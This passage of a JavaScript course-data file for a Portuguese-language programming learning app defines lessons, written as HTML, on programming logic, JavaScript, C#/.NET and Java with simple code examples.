/* ============ DADOS DOS CURSOS ============
   Cada lição: { id, title, minutes, content (HTML) }
   XP por lição: 50
================================================ */

const COURSES = [

// ============================================================
// 1. LÓGICA DE PROGRAMAÇÃO (BÁSICO)
// ============================================================
{
  id: 'logica',
  name: 'Lógica de Programação',
  icon: '🧠',
  tag: 'Básico',
  duration: '240 dias',
  category: 'Programação',
  desc: 'A base de tudo: pensamento computacional, variáveis, condições e loops.',
  lessons: [
    {
      id: 'log-1', title: 'O que é programação?', minutes: 20,
      content: `
<h2>Bem-vindo ao mundo da programação</h2>
<p>Programar é dar <strong>instruções exatas</strong> a um computador para que ele resolva um problema. Assim como uma receita de bolo, um programa é uma sequência de passos lógicos.</p>
<h2>Como um programa funciona</h2>
<ul>
<li><strong>Entrada (input):</strong> dados que o programa recebe (teclado, arquivo, rede).</li>
<li><strong>Processamento:</strong> o computador transforma esses dados seguindo suas regras.</li>
<li><strong>Saída (output):</strong> o resultado exibido (tela, som, arquivo).</li>
</ul>
<h2>Pensamento computacional</h2>
<p>Antes de escrever código, todo programador profissional usa 4 pilares:</p>
<ol>
<li><strong>Decomposição:</strong> quebrar o problema grande em pedaços pequenos.</li>
<li><strong>Reconhecimento de padrões:</strong> encontrar semelhanças entre problemas.</li>
<li><strong>Abstração:</strong> focar no essencial, ignorar detalhes irrelevantes.</li>
<li><strong>Algoritmos:</strong> criar o passo a passo da solução.</li>
</ol>
<div class="tip">💡 Dica: os melhores programadores gastam mais tempo <em>planejando</em> do que digitando código.</div>
<h2>Exercite agora</h2>
<p>Escolha uma tarefa do seu dia (ex: fazer café) e escreva em papel todos os passos, sem pular nenhum. Isso é um algoritmo!</p>`
    },
    {
      id: 'log-2', title: 'Variáveis e tipos de dados', minutes: 24,
      content: `
<h2>O que é uma variável?</h2>
<p>Uma variável é um <strong>espaço nomeado na memória</strong> onde guardamos valores para usar depois. Pense nela como uma etiqueta em uma caixa.</p>
<pre>idade = 25
nome = "Rafael"
saldo = 1500.75</pre>
<h2>Tipos de dados principais</h2>
<ul>
<li><strong>Inteiro (int):</strong> números sem casas decimais → <code>42</code>, <code>-7</code></li>
<li><strong>Real (float/double):</strong> números decimais → <code>3.14</code>, <code>99.9</code></li>
<li><strong>Texto (string):</strong> cadeias de caracteres → <code>"olá"</code></li>
<li><strong>Booleano (bool):</strong> verdadeiro ou falso → <code>true</code> / <code>false</code></li>
</ul>
<h2>Boas práticas de nomeação</h2>
<ul>
<li>Use nomes descritivos: <code>saldoDaConta</code> em vez de <code>x</code>.</li>
<li>Nunca comece com número: <code>1usuario</code> ❌ → <code>usuario1</code> ✅</li>
<li>Evite palavras reservadas da linguagem (<code>if</code>, <code>for</code>, <code>class</code>).</li>
</ul>
<div class="tip">💡 Convenção: em JavaScript e Java usamos <code>camelCase</code>; em C# classes usam <code>PascalCase</code>.</div>`
    },
    {
      id: 'log-3', title: 'Operadores e expressões', minutes: 20,
      content: `
<h2>Operadores aritméticos</h2>
<pre>+ adição        →  5 + 3 = 8
- subtração     →  5 - 3 = 2
* multiplicação →  5 * 3 = 15
/ divisão       →  10 / 2 = 5
% módulo (resto)→  10 % 3 = 1</pre>
<h2>Operadores de comparação</h2>
<pre>==  igual a        !=  diferente de
&gt;   maior que      &lt;   menor que
&gt;=  maior ou igual &lt;=  menor ou igual</pre>
<h2>Operadores lógicos</h2>
<ul>
<li><code>&amp;&amp;</code> (E): verdadeiro só se <strong>ambos</strong> forem verdadeiros.</li>
<li><code>||</code> (OU): verdadeiro se <strong>pelo menos um</strong> for verdadeiro.</li>
<li><code>!</code> (NÃO): inverte o valor.</li>
</ul>
<h2>Precedência</h2>
<p>Matemática vale: parênteses → multiplic/divisão → soma/subtração.</p>
<pre>resultado = 2 + 3 * 4      // = 14, não 20
resultado = (2 + 3) * 4    // = 20</pre>
<div class="tip">⚠ Cuidado com divisão inteira: em muitas linguagens <code>7 / 2</code> resulta em <code>3</code>, não <code>3.5</code>, se as operações forem entre inteiros.</div>`
    },
    {
      id: 'log-4', title: 'Estruturas condicionais (if/else)', minutes: 24,
      content: `
<h2>Tomando decisões</h2>
<p>Programas raramente são lineares — eles <strong>decidem</strong> o que fazer conforme condições.</p>
<pre>se (nota &gt;= 7) {
    mostrar("Aprovado!")
} senao {
    mostrar("Reprovado. Estude mais!")
}</pre>
<h2>Condições encadeadas</h2>
<pre>se (media &gt;= 9) {
    mostrar("Excelente")
} senao se (media &gt;= 7) {
    mostrar("Bom")
} senao se (media &gt;= 5) {
    mostrar("Recuperação")
} senao {
    mostrar("Reprovado")
}</pre>
<h2>Operador ternário</h2>
<p>Uma forma resumida de if/else em uma linha:</p>
<pre>status = (idade &gt;= 18) ? "adulto" : "menor"</pre>
<h2>Switch/case</h2>
<p>Quando você compara uma variável com vários valores fixos:</p>
<pre>escolha (dia) {
    caso "segunda": mostrar("Início de semana")
    caso "sexta":   mostrar("Sextou!")
    padrao:         mostrar("Dia normal")
}</pre>
<div class="tip">💡 Regra de ouro: todo <code>if</code> deve ter um caminho claro para o "caso contrário". Condições sem <code>else</code> escondem bugs.</div>`
    },
    {
      id: 'log-5', title: 'Laços de repetição (loops)', minutes: 28,
      content: `
<h2>Repetir sem repetir trabalho</h2>
<p>Loops executam um bloco de código várias vezes. Existem três tipos clássicos:</p>
<h2>1. While (enquanto)</h2>
<pre>contador = 0
enquanto (contador &lt; 5) {
    mostrar("Passo " + contador)
    contador = contador + 1
}</pre>
<h2>2. For (para)</h2>
<p>Quando você sabe <strong>quantas vezes</strong> repetir:</p>
<pre>para (i = 0; i &lt; 10; i++) {
    mostrar(i)   // 0 1 2 3 4 5 6 7 8 9
}</pre>
<h2>3. Do-while (faça enquanto)</h2>
<p>Executa o bloco <strong>pelo menos uma vez</strong>:</p>
<pre>fazer {
    mostrar("Menu principal")
} enquanto (opcao != 0)</pre>
<h2>Erros fatais</h2>
<ul>
<li><strong>Loop infinito:</strong> esquecer de incrementar o contador. <code>while(true)</code> sem saída trava o programa.</li>
<li><strong>Loop invertido:</strong> <code>for(i=0; i&gt;5; i++)</code> nunca executa.</li>
</ul>
<div class="tip">💡 Desafio mental: quantas vezes o loop <code>for(i=0; i&lt;5; i++)</code> executa? Resposta: 5 vezes (0,1,2,3,4).</div>`
    },
    {
      id: 'log-6', title: 'Vetores e arrays', minutes: 24,
      content: `
<h2>Listas de valores</h2>
<p>Um array (vetor) guarda <strong>vários valores</strong> em uma estrutura contígua, acessados por índice.</p>
<pre>notas = [8.5, 7.0, 9.2, 6.8]
// índices:  0    1    2    3</pre>
<div class="tip">⚠ Na maioria das linguagens (C, Java, JavaScript), os índices começam em <strong>0</strong>, não em 1. O primeiro elemento é <code>array[0]</code>.</div>
<h2>Operações comuns</h2>
<pre>notas[0]           // acessa o primeiro → 8.5
notas[4] = 10      // altera/insere posição 4
tamanho = notas.comprimento()   // 4</pre>
<h2>Percorrendo com loop</h2>
<pre>para (i = 0; i &lt; notas.comprimento(); i++) {
    mostrar("Nota " + i + ": " + notas[i])
}</pre>
<h2>Matrizes</h2>
<p>Matriz = array de arrays (linhas e colunas):</p>
<pre>matriz = [[1,2,3], [4,5,6], [7,8,9]]
matriz[1][2]  // linha 1, coluna 2 → 6</pre>
<div class="tip">💡 Em linguagens modernas existem estruturas dinâmicas (List, Vector) que crescem sozinhas — mas entender array fixo é a base para tudo.</div>`
    },
    {
      id: 'log-7', title: 'Funções', minutes: 24,
      content: `
<h2>Blocos reutilizáveis</h2>
<p>Função é um bloco de código com nome que recebe entradas, faz algo e devolve uma saída. Elimina repetição e organiza o código.</p>
<pre>funcao somar(a, b) {
    resultado = a + b
    retorne resultado
}

total = somar(15, 27)   // 42</pre>
<h2>Anatomia</h2>
<ul>
<li><strong>Parâmetros:</strong> entradas da função (<code>a</code>, <code>b</code>).</li>
<li><strong>Corpo:</strong> o que ela faz.</li>
<li><strong>Retorno:</strong> o resultado (<code>return</code>). Sem retorno, a função só executa ações.</li>
</ul>
<h2>Escopo</h2>
<p>Variáveis criadas dentro da função só existem dentro dela:</p>
<pre>funcao teste() {
    segredo = 10    // local!
}
teste()
mostrar(segredo)   // ERRO: segredo não existe aqui</pre>
<h2>Funções puras</h2>
<p>As melhores funções: sempre devolvem o mesmo resultado para as mesmas entradas e não modificam nada de fora.</p>
<div class="tip">💡 Regra dos programadores: se você copiar e colar código duas vezes, extraia para uma função.</div>`
    },
    {
      id: 'log-8', title: 'Introdução à orientação a objetos', minutes: 30,
      content: `
<h2>Pensando como o mundo real</h2>
<p>POO (Programação Orientada a Objetos) organiza código em <strong>objetos</strong> que combinam dados e comportamento.</p>
<h2>Classe vs Objeto</h2>
<ul>
<li><strong>Classe:</strong> a planta/forma (molde).</li>
<li><strong>Objeto:</strong> a construção a partir da planta (exemplo real).</li>
</ul>
<pre>classe Carro {
    // dados (atributos)
    marca, modelo, ano

    // comportamento (métodos)
    funcao acelerar() {
        mostrar("Vrum! " + marca + " acelerando")
    }

    funcao frear() {
        mostrar("Freando...")
    }
}

meuCbro = novo Carro("Toyota", "Corolla", 2024)
meuCbro.acelerar()</pre>
<h2>Os 4 pilares</h2>
<ol>
<li><strong>Encapsulamento:</strong> esconder os detalhes internos, expondo só o necessário.</li>
<li><strong>Herança:</strong> uma classe pode herdar de outra (Carro é um Veículo).</li>
<li><strong>Polimorfismo:</strong> métodos diferentes com o mesmo nome.</li>
<li><strong>Abstração:</strong> modelar só o essencial do problema.</li>
</ol>
<div class="tip">💡 Se você dominar essa lição, as linguagens Java, C# e JavaScript ficarão muito mais fáceis.</div>`
    }
  ]
},

// ============================================================
// 2. JAVASCRIPT
// ============================================================
{
  id: 'javascript',
  name: 'JavaScript',
  icon: '⚡',
  tag: 'Intermediário',
  duration: '240 dias',
  category: 'Programação',
  desc: 'A linguagem da web e do Node.js. Sintaxe moderna, assincronismo e DOM.',
  lessons: [
    {
      id: 'js-1', title: 'Fundamentos e sintaxe', minutes: 24,
      content: `
<h2>Por que JavaScript?</h2>
<p>JavaScript roda em todo navegador, no servidor (Node.js) e até em apps desktop (Electron — este app que você está usando!). É a linguagem mais usada do mundo.</p>
<h2>Variáveis modernas</h2>
<pre>const nome = "Rafael";    // constante (não reatribui)
let idade = 25;           // pode mudar
var antigo = "evite";     // escopo Functions (legado)</pre>
<div class="tip">💡 Use <code>const</code> por padrão. Só use <code>let</code> quando o valor realmente muda. Esqueça <code>var</code>.</div>
<h2>Template strings</h2>
<pre>const usuario = "Ana";
const msg = \`Olá, \${usuario}! Você tem \${2 + 2} mensagens.\`;
// "Olá, Ana! Você tem 4 mensagens."</pre>
<h2>Tipos primitivos</h2>
<ul>
<li><code>string</code>, <code>number</code>, <code>boolean</code>, <code>null</code>, <code>undefined</code>, <code>symbol</code>, <code>bigint</code></li>
</ul>
<h2>Funções de seta (arrow functions)</h2>
<pre>const somar = (a, b) =&gt; a + b;
const quadrado = x =&gt; x * x;
const logar = () =&gt; console.log("oi");</pre>
<h2>Operador spread e desestruturação</h2>
<pre>const nums = [1, 2, 3];
const cópia = [...nums, 4];           // spread
const { nome, idade } = usuario;      // desestruturação objeto</pre>`
    },
    {
      id: 'js-2', title: 'Condicionais e loops em JS', minutes: 20,
      content: `
<h2>if / else / else if</h2>
<pre>const nota = 8;
if (nota &gt;= 9) {
    console.log("Excelente");
} else if (nota &gt;= 7) {
    console.log("Aprovado");
} else {
    console.log("Reprovado");
}</pre>
<h2>for clássico e for...of</h2>
<pre>for (let i = 0; i &lt; 5; i++) console.log(i);

const frutas = ["maçã", "banana", "uva"];
for (const fruta of frutas) console.log(fruta);</pre>
<h2>for...in (objetos) e while</h2>
<pre>const pessoa = { nome: "Ana", idade: 30 };
for (const chave in pessoa) console.log(chave);

let n = 0;
while (n &lt; 3) { console.log(n); n++; }</pre>
<h2>Operador ternário</h2>
<pre>const status = idade &gt;= 18 ? "adulto" : "menor";</pre>
<h2>Switch</h2>
<pre>switch (dia) {
    case "seg": console.log("Segunda"); break;
    case "sex": console.log("Sexta!"); break;
    default: console.log("Outro dia");
}</pre>
<div class="tip">⚠ Não esqueça o <code>break</code> no switch — sem ele, a execução "vaza" para o próximo case.</div>`
    },
    {
      id: 'js-3', title: 'Arrays e objetos', minutes: 28,
      content: `
<h2>Métodos essenciais de array</h2>
<pre>const nums = [5, 2, 8, 1];

nums.push(9);        // adiciona no fim
nums.pop();          // remove do fim
nums.shift();        // remove do início
nums.length;         // tamanho

// Os 3 poderosos:
nums.map(n =&gt; n * 2);              // transforma cada item
nums.filter(n =&gt; n &gt; 3);           // filtra
nums.reduce((acc, n) =&gt; acc + n, 0); // soma tudo
nums.find(n =&gt; n &gt; 4);             // encontra primeiro
nums.includes(8);                  // existe?
nums.sort((a, b) =&gt; a - b);        // ordena</pre>
<h2>Objetos</h2>
<pre>const usuario = {
    nome: "Rafael",
    senha: "123",           // nunca guarde senha assim!
    endereco: {
        cidade: "São Paulo",
        estado: "SP"
    }
};

usuario.nome;               // acesso
usuario["nome"];            // acesso dinâmico
usuario.email = "a@b.com";  // criar propriedade
delete usuario.senha;       // remover

// Object.keys / values / entries
Object.keys(usuario);    // ["nome", "endereco", ...]</pre>
<h2>JSON</h2>
<pre>const texto = JSON.stringify(usuario);     // objeto → texto
const deVolta = JSON.parse(texto);         // texto → objeto</pre>
<div class="tip">💡 JSON é o formato de troca de dados da web. Praticamente toda API fala JSON.</div>`
    },
    {
      id: 'js-4', title: 'Funções e escopo', minutes: 20,
      content: `
<h2>Tipos de função</h2>
<pre>// declaração (hoisting: pode usar antes de declarar)
function somar(a, b) { return a + b; }

// expressão
const subtrair = function(a, b) { return a - b; };

// arrow function
const dividir = (a, b) =&gt; a / b;</pre>
<h2>Parâmetros padrão e rest</h2>
<pre>function saudar(nome = "visitante") {
    return \`Olá, \${nome}!\`;
}

function soma(...numeros) {   // rest: vira array
    return numeros.reduce((a, b) =&gt; a + b, 0);
}
soma(1, 2, 3);  // 6</pre>
<h2>Closures (funções que lembram)</h2>
<pre>function contador() {
    let n = 0;
    return () =&gt; ++n;
}
const c = contador();
c(); // 1
c(); // 2  ← n vive dentro do closure</pre>
<h2>Callback</h2>
<p>Função passada como argumento — base da programação assíncrona:</p>
<pre>botao.addEventListener("click", () =&gt; {
    console.log("clicado!");
});</pre>
<div class="tip">💡 Entender closure é o divisor de águas entre programador júnior e pleno.</div>`
    },
    {
      id: 'js-5', title: 'DOM: manipulando a página', minutes: 28,
      content: `
<h2>O que é o DOM?</h2>
<p>O DOM (Document Object Model) é a árvore de elementos da página HTML que o JavaScript pode ler e modificar em tempo real.</p>
<h2>Selecionar elementos</h2>
<pre>const titulo = document.querySelector("h1");
const botoes = document.querySelectorAll(".btn");
const peloId = document.getElementById("app");</pre>
<h2>Modificar</h2>
<pre>titulo.textContent = "Novo título";
titulo.innerHTML = "&lt;em&gt;Ênfase&lt;/em&gt;";
titulo.style.color = "blue";
titulo.classList.add("ativo");
titulo.classList.toggle("escuro");</pre>
<h2>Criar elementos</h2>
<pre>const novo = document.createElement("li");
novo.textContent = "Item novo";
document.querySelector("ul").appendChild(novo);</pre>
<h2>Eventos</h2>
<pre>document.querySelector("button").addEventListener("click", (e) =&gt; {
    console.log("Clique!", e.target);
});

// Delegação: um listener para a lista toda
lista.addEventListener("click", (e) =&gt; {
    if (e.target.matches("li")) fazerAlgo(e.target);
});</pre>
<div class="tip">💡 Este app que você usa é feito exatamente com essa técnica: HTML + CSS + JS manipulado pelo DOM.</div>`
    },
    {
      id: 'js-6', title: 'Assíncrono: Promises e async/await', minutes: 32,
      content: `
<h2>O problema</h2>
<p>Operações como buscar dados de uma API demoram. Se o código esperasse parado, a interface congelaria. JavaScript resolve com <strong>event loop</strong>.</p>
<h2>Callbacks (jeito antigo)</h2>
<pre>lerArquivo("a.txt", (erro, dados) =&gt; {
    lerArquivo("b.txt", (erro2, dados2) =&gt; {
        // "pyramid of doom" 😱
    });
});</pre>
<h2>Promises</h2>
<pre>const promesa = fetch("https://api.exemplo.com/dados");

promesa
    .then(resposta =&gt; resposta.json())
    .then(dados =&gt; console.log(dados))
    .catch(erro =&gt; console.error("Falhou:", erro));</pre>
<h2>async/await (jeito moderno)</h2>
<pre>async function buscarDados() {
    try {
        const resposta = await fetch("https://api.exemplo.com/dados");
        const dados = await resposta.json();
        console.log(dados);
    } catch (erro) {
        console.error("Falhou:", erro);
    }
}</pre>
<h2>Paralelismo</h2>
<pre>const [users, posts] = await Promise.all([
    fetch("/users").then(r =&gt; r.json()),
    fetch("/posts").then(r =&gt; r.json())
]);</pre>
<div class="tip">💡 <code>await</code> só pode ser usado dentro de função <code>async</code>. Sempre trate erros com <code>try/catch</code>.</div>`
    },
    {
      id: 'js-7', title: 'Node.js e npm', minutes: 24,
      content: `
<h2>JavaScript fora do navegador</h2>
<p>Node.js executa JS no computador/servidor. Com ele criamos APIs, CLIs, apps desktop (Electron) e bots.</p>
<h2>Módulos</h2>
<pre>// CommonJS (padrão clássico)
const fs = require("fs");
module.exports = { minhaFuncao };

// ES Modules (moderno)
import fs from "fs";
export default minhaFuncao;</pre>
<h2>npm — o gerenciador de pacotes</h2>
<pre>npm init                 // cria package.json
npm install axios        // instala dependência
npm install -D electron  // dependência de dev
npm run build            // executa script definido</pre>
<h2>package.json</h2>
<pre>{
  "name": "meu-projeto",
  "version": "1.0.0",
  "scripts": {
    "start": "node index.js"
  },
  "dependencies": {
    "axios": "^1.6.0"
  }
}</pre>
<h2>Lendo arquivos</h2>
<pre>const fs = require("fs");
const dados = fs.readFileSync("arquivo.txt", "utf8");
fs.writeFileSync("saida.txt", "conteúdo");</pre>
<div class="tip">💡 Este app Millionário Academy usa exatamente esse fluxo: Node + npm + Electron para virar um .exe.</div>`
    }
  ]
},

// ============================================================
// 3. C# / .NET
// ============================================================
{
  id: 'csharp',
  name: 'C# e .NET',
  icon: '🔷',
  tag: 'Intermediário',
  duration: '240 dias',
  category: 'Programação',
  desc: 'Linguagem corporativa da Microsoft: tipos fortes, POO completa e ecossistema .NET.',
  lessons: [
    {
      id: 'cs-1', title: 'Fundamentos de C#', minutes: 24,
      content: `
<h2>O que é C#?</h2>
<p>C# é uma linguagem <strong>tipada, compilada e orientada a objetos</strong> criada pela Microsoft. Roda no .NET — usado em apps Windows, servidores, jogos (Unity) e web.</p>
<h2>Primeiro programa</h2>
<pre>using System;

class Program {
    static void Main() {
        Console.WriteLine("Olá, mundo!");
    }
}</pre>
<h2>Variáveis e tipos</h2>
<pre>int idade = 25;                    // inteiro
double preco = 19.99;              // decimal
string nome = "Rafael";            // texto
bool ativo = true;                 // booleano
char letra = 'A';                  // caractere
var automatico = 42;               // tipo inferido (int)</pre>
<div class="tip">⚠ C# é <strong>fortemente tipado</strong>: <code>int x = "texto"</code> nem compila. Isso pega bugs em tempo de compilação, não em produção.</div>
<h2>Conversão de tipos</h2>
<pre>int n = int.Parse("123");
string s = preco.ToString();
double d = Convert.ToDouble(n);
int truncado = (int) 9.7;   // cast → 9</pre>
<h2>Entrada do usuário</h2>
<pre>string entrada = Console.ReadLine();
int numero = int.Parse(entrada);</pre>`
    },
    {
      id: 'cs-2', title: 'Estruturas de controle', minutes: 20,
      content: `
<h2>if / else if / else</h2>
<pre>if (nota &gt;= 90) {
    Console.WriteLine("A");
} else if (nota &gt;= 70) {
    Console.WriteLine("B");
} else {
    Console.WriteLine("Reprovado");
}</pre>
<h2>switch expression (moderno, C# 8+)</h2>
<pre>string resultado = dia switch {
    "Sábado" or "Domingo" =&gt; "Fim de semana",
    "Segunda" =&gt; "Começa a semana",
    _ =&gt; "Dia normal"
};</pre>
<h2>Loops</h2>
<pre>// for
for (int i = 0; i &lt; 10; i++) {
    Console.WriteLine(i);
}

// foreach (percorre coleções)
foreach (string fruta in frutas) {
    Console.WriteLine(fruta);
}

// while / do-while
while (tentativas &lt; 3) {
    tentativas++;
}</pre>
<h2>break e continue</h2>
<pre>for (int i = 0; i &lt; 100; i++) {
    if (i == 5) break;      // sai do loop
    if (i % 2 == 0) continue;  // pula para próximo
}</pre>
<div class="tip">💡 <code>foreach</code> é a forma mais segura de percorrer coleções — evita erros de índice fora do limite.</div>`
    },
    {
      id: 'cs-3', title: 'Coleções: arrays e List', minutes: 24,
      content: `
<h2>Arrays</h2>
<pre>int[] notas = new int[4];        // tamanho fixo
notas[0] = 8;

int[] valores = { 5, 2, 8, 1 };  // inicialização

int[] ordenado = valores;
Array.Sort(ordenado);            // [1, 2, 5, 8]</pre>
<h2>List&lt;T&gt; (dinâmica)</h2>
<pre>using System.Collections.Generic;

List&lt;string&gt; nomes = new List&lt;string&gt;();
nomes.Add("Ana");
nomes.Add("Bruno");
nomes.Remove("Ana");
Console.WriteLine(nomes.Count);      // 1
Console.WriteLine(nomes[0]);         // "Bruno"</pre>
<h2>Dicionários (chave → valor)</h2>
<pre>Dictionary&lt;string, int&gt; idades = new Dictionary&lt;string, int&gt;();
idades["Rafael"] = 25;

if (idades.ContainsKey("Rafael")) {
    Console.WriteLine(idades["Rafael"]);
}</pre>
<h2>Linq — a força do C#</h2>
<pre>var maiores = numeros.Where(n =&gt; n &gt; 18).ToList();
var soma = numeros.Sum();
var primeiro = numeros.FirstOrDefault(n =&gt; n &gt; 10);
var ordenados = numeros.OrderByDescending(n =&gt; n);</pre>
<div class="tip">💡 LINQ é um dos recursos mais amados de C#: consulta dados como se fosse SQL, direto no código.</div>`
    },
    {
      id: 'cs-4', title: 'Classes, objetos e POO', minutes: 30,
      content: `
<h2>Classe completa</h2>
<pre>public class ContaBancaria {
    // campos privados (encapsulamento)
    private decimal _saldo;
    public string Titular { get; set; }

    // construtor
    public ContaBancaria(string titular, decimal saldoInicial) {
        Titular = titular;
        _saldo = saldoInicial;
    }

    // propriedades com validação
    public decimal Saldo {
        get { return _saldo; }
    }

    // métodos
    public void Depositar(decimal valor) {
        if (valor &lt;= 0) throw new ArgumentException("Valor inválido");
        _saldo += valor;
    }

    public bool Sacar(decimal valor) {
        if (valor &gt; _saldo) return false;
        _saldo -= valor;
        return true;
    }
}</pre>
<h2>Usando a classe</h2>
<pre>var conta = new ContaBancaria("Rafael", 1000m);
conta.Depositar(500m);
conta.Sacar(200m);
Console.WriteLine(conta.Saldo);  // 1300</pre>
<h2>Herança</h2>
<pre>public class ContaPoupanca : ContaBancaria {
    public double TaxaJuros { get; set; }

    public ContaPoupanca(string titular, decimal saldo)
        : base(titular, saldo) { }

    public void RenderizarJuros() {
        _saldo += _saldo * (decimal)TaxaJuros;
    }
}</pre>
<h2>Interfaces</h2>
<pre>public interface IFechavel {
    void Fechar();
}

public class Servidor : IFechavel {
    public void Fechar() { /* ... */ }
}</pre>
<div class="tip">💡 Propriedades com <code>{ get; set; }</code> são atalhos do compilador — use-as em vez de escrever get/set manualmente.</div>`
    },
    {
      id: 'cs-5', title: 'Tratamento de erros', minutes: 20,
      content: `
<h2>try / catch / finally</h2>
<pre>try {
    int n = int.Parse(entradaInvalida);   // pode lançar exceção
    Console.WriteLine(n);
} catch (FormatException) {
    Console.WriteLine("Número inválido!");
} catch (Exception ex) {
    Console.WriteLine("Erro: " + ex.Message);
} finally {
    Console.WriteLine("Sempre executa (limpeza)");
}</pre>
<h2>Tipos de exceções comuns</h2>
<ul>
<li><code>FormatException</code> — texto não converte para número.</li>
<li><code>NullReferenceException</code> — acessou objeto nulo.</li>
<li><code>IndexOutOfRangeException</code> — índice fora do array.</li>
<li><code>DivideByZeroException</code> — divisão por zero.</li>
</ul>
<h2>Lançando exceções</h2>
<pre>public void Retirar(decimal valor) {
    if (valor &lt; 0)
        throw new ArgumentException("Valor não pode ser negativo");
}</pre>
<h2>Exceções customizadas</h2>
<pre>public class SaldoInsuficienteException : Exception {
    public SaldoInsuficienteException(string msg) : base(msg) { }
}</pre>
<div class="tip">💡 Nunca capture <code>Exception</code> genérico sem registrar o erro — você esconde bugs. Capture específico.</div>`
    },
    {
      id: 'cs-6', title: 'C# avançado: async e LINQ', minutes: 28,
      content: `
<h2>Programação assíncrona</h2>
<pre>using System.Net.Http;

async Task&lt;string&gt; BuscarAsync() {
    using var http = new HttpClient();
    string json = await http.GetStringAsync("https://api.exemplo.com");
    return json;
}

// Uso:
string resultado = await BuscarAsync();</pre>
<h2>Por que async?</h2>
<p>Em servidores, <code>await</code> libera a thread enquanto espera I/O — o servidor atende milhares de requisições com poucas threads.</p>
<h2>LINQ avançado</h2>
<pre>var consulta = from n in numeros
               where n &gt; 10
               orderby n descending
               select n * 2;

// ou fluent:
var resultado = numeros
    .Where(n =&gt; n &gt; 10)
    .OrderByDescending(n =&gt; n)
    .Select(n =&gt; n * 2)
    .Take(5)
    .ToList();</pre>
<h2>Genéricos</h2>
<pre>public class Cache&lt;T&gt; {
    private Dictionary&lt;string, T&gt; _itens = new();

    public void Adicionar(string chave, T valor) =&gt; _itens[chave] = valor;
    public T Obter(string chave) =&gt; _itens.TryGetValue(chave, out var v) ? v : default;
}</pre>
<h2>Records (C# 9+)</h2>
<pre>public record Pessoa(string Nome, int Idade);

var p = new Pessoa("Ana", 30);
var p2 = p with { Idade = 31 };  // cópia imutável</pre>
<div class="tip">💡 C# moderno é muito mais conciso: records, target-typed new, pattern matching... sempre olhe a versão da linguagem.</div>`
    }
  ]
},

// ============================================================
// 4. JAVA
// ============================================================
{
  id: 'java',
  name: 'Java',
  icon: '☕',
  tag: 'Intermediário',
  duration: '240 dias',
  category: 'Programação',
  desc: 'Robusta e portátil: "escreva uma vez, rode em qualquer lugar". Base do Android e enterprise.',
  lessons: [
    {
      id: 'jv-1', title: 'Fundamentos de Java', minutes: 24,
      content: `
<h2>O lema do Java</h2>
<p>"Write Once, Run Anywhere" — o código compila para <strong>bytecode</strong>, que roda na JVM (Java Virtual Machine) em qualquer sistema.</p>
<h2>Primeiro programa</h2>
<pre>public class Main {
    public static void main(String[] args) {
        System.out.println("Olá, mundo!");
    }
}</pre>
<h2>Variáveis e tipos</h2>
<pre>int idade = 25;                 // 32 bits
long populacao = 8_000_000_000L; // 64 bits
double preco = 19.99;
float taxa = 0.05f;
char letra = 'A';
boolean ativo = true;
String nome = "Rafael";          // objeto, não primitivo</pre>
<h2>Operadores</h2>
<pre>int a = 10, b = 3;
a / b    // 3 (divisão inteira!)
a % b    // 1 (resto)
a++      // incremento pós-fixado</pre>
<div class="tip">⚠ Em Java <code>10 / 3</code> dá <code>3</code>, não <code>3.33</code>. Para decimal use <code>10.0 / 3</code>.</div>
<h2>Scanner (entrada)</h2>
<pre>import java.util.Scanner;

Scanner sc = new Scanner(System.in);
System.out.print("Nome: ");
String nome = sc.nextLine();
System.out.print("Idade: ");
int idade = sc.nextInt();</pre>`
    },
    {
      id: 'jv-2', title: 'Controle de fluxo', minutes: 20,
      content: `
<h2>if / else if / else</h2>
<pre>if (idade &gt;= 18) {
    System.out.println("Maior de idade");
} else if (idade &gt;= 15) {
    System.out.println("Adolescente");
} else {
    System.out.println("Criança");
}</pre>
<h2>switch moderno (Java 14+)</h2>
<pre>String dia = switch (numero) {
    case 1 -&gt; "Segunda";
    case 2 -&gt; "Terça";
    case 6, 7 -&gt; "Fim de semana";
    default -&gt; "Dia inválido";
};</pre>
<h2>Loops</h2>
<pre>// for
for (int i = 0; i &lt; 5; i++) {
    System.out.println(i);
}

// enhanced for (foreach)
for (String fruta : frutas) {
    System.out.println(fruta);
}

// while / do-while
int n = 0;
while (n &lt; 3) n++;

do {
    System.out.println("ao menos uma vez");
} while (false);</pre>
<h2>break, continue, labels</h2>
<pre>externo:
for (int i = 0; i &lt; 10; i++) {
    for (int j = 0; j &lt; 10; j++) {
        if (i * j &gt; 20) break externo;  // sai dos dois
    }
}</pre>`
    },
    {
      id: 'jv-3', title: 'Arrays, List e Streams', minutes: 26,
      content: `
<h2>Arrays</h2>
<pre>int[] notas = new int[4];
notas[0] = 8;

int[] valores = {5, 2, 8, 1};
Arrays.sort(valores);
System.out.println(Arrays.toString(valores));</pre>
<h2>ArrayList</h2>
<pre>import java.util.ArrayList;

ArrayList&lt;String&gt; nomes = new ArrayList&lt;&gt;();
nomes.add("Ana");
nomes.add("Bruno");
nomes.remove("Ana");
System.out.println(nomes.size());
System.out.println(nomes.get(0));</pre>
<h2>Heterogeneous? Não!</h2>
<p>Generics garantem tipo: <code>ArrayList&lt;String&gt;</code> só aceita String — erro de compilação, não em runtime.</p>
<h2>Streams (Java 8+)</h2>
<pre>import java.util.stream.*;

List&lt;Integer&gt; numeros = Arrays.asList(1, 2, 3, 4, 5, 6);

int soma = numeros.stream()
    .filter(n -&gt; n % 2 == 0)   // pares
    .mapToInt(Integer::intValue)
    .sum();                    // 12

List&lt;String&gt; maiusculas = nomes.stream()
    .map(String::toUpperCase)
    .collect(Collectors.toList());</pre>
<div class="tip">💡 Streams tornam o Java funcional: filtre, mapeie e reduza coleções em uma cadeia elegante.</div>`
    },
    {
      id: 'jv-4', title: 'POO em Java', minutes: 30,
      content: `
<h2>Classe completa</h2>
<pre>public class ContaBancaria {
    private double saldo;          // encapsulado
    private final String titular;  // não muda após criar

    // construtor
    public ContaBancaria(String titular, double saldoInicial) {
        this.titular = titular;
        this.saldo = saldoInicial;
    }

    // getters
    public double getSaldo() { return saldo; }
    public String getTitular() { return titular; }

    // métodos
    public void depositar(double valor) {
        if (valor &lt;= 0) throw new IllegalArgumentException("Inválido");
        saldo += valor;
    }

    public boolean sacar(double valor) {
        if (valor &gt; saldo) return false;
        saldo -= valor;
        return true;
    }

    @Override
    public String toString() {
        return "Conta de " + titular + ": R$ " + saldo;
    }
}</pre>
<h2>Herança e polimorfismo</h2>
<pre>public class ContaPoupanca extends ContaBancaria {
    private double juros;

    public ContaPoupanca(String titular, double saldo, double juros) {
        super(titular, saldo);
        this.juros = juros;
    }

    @Override
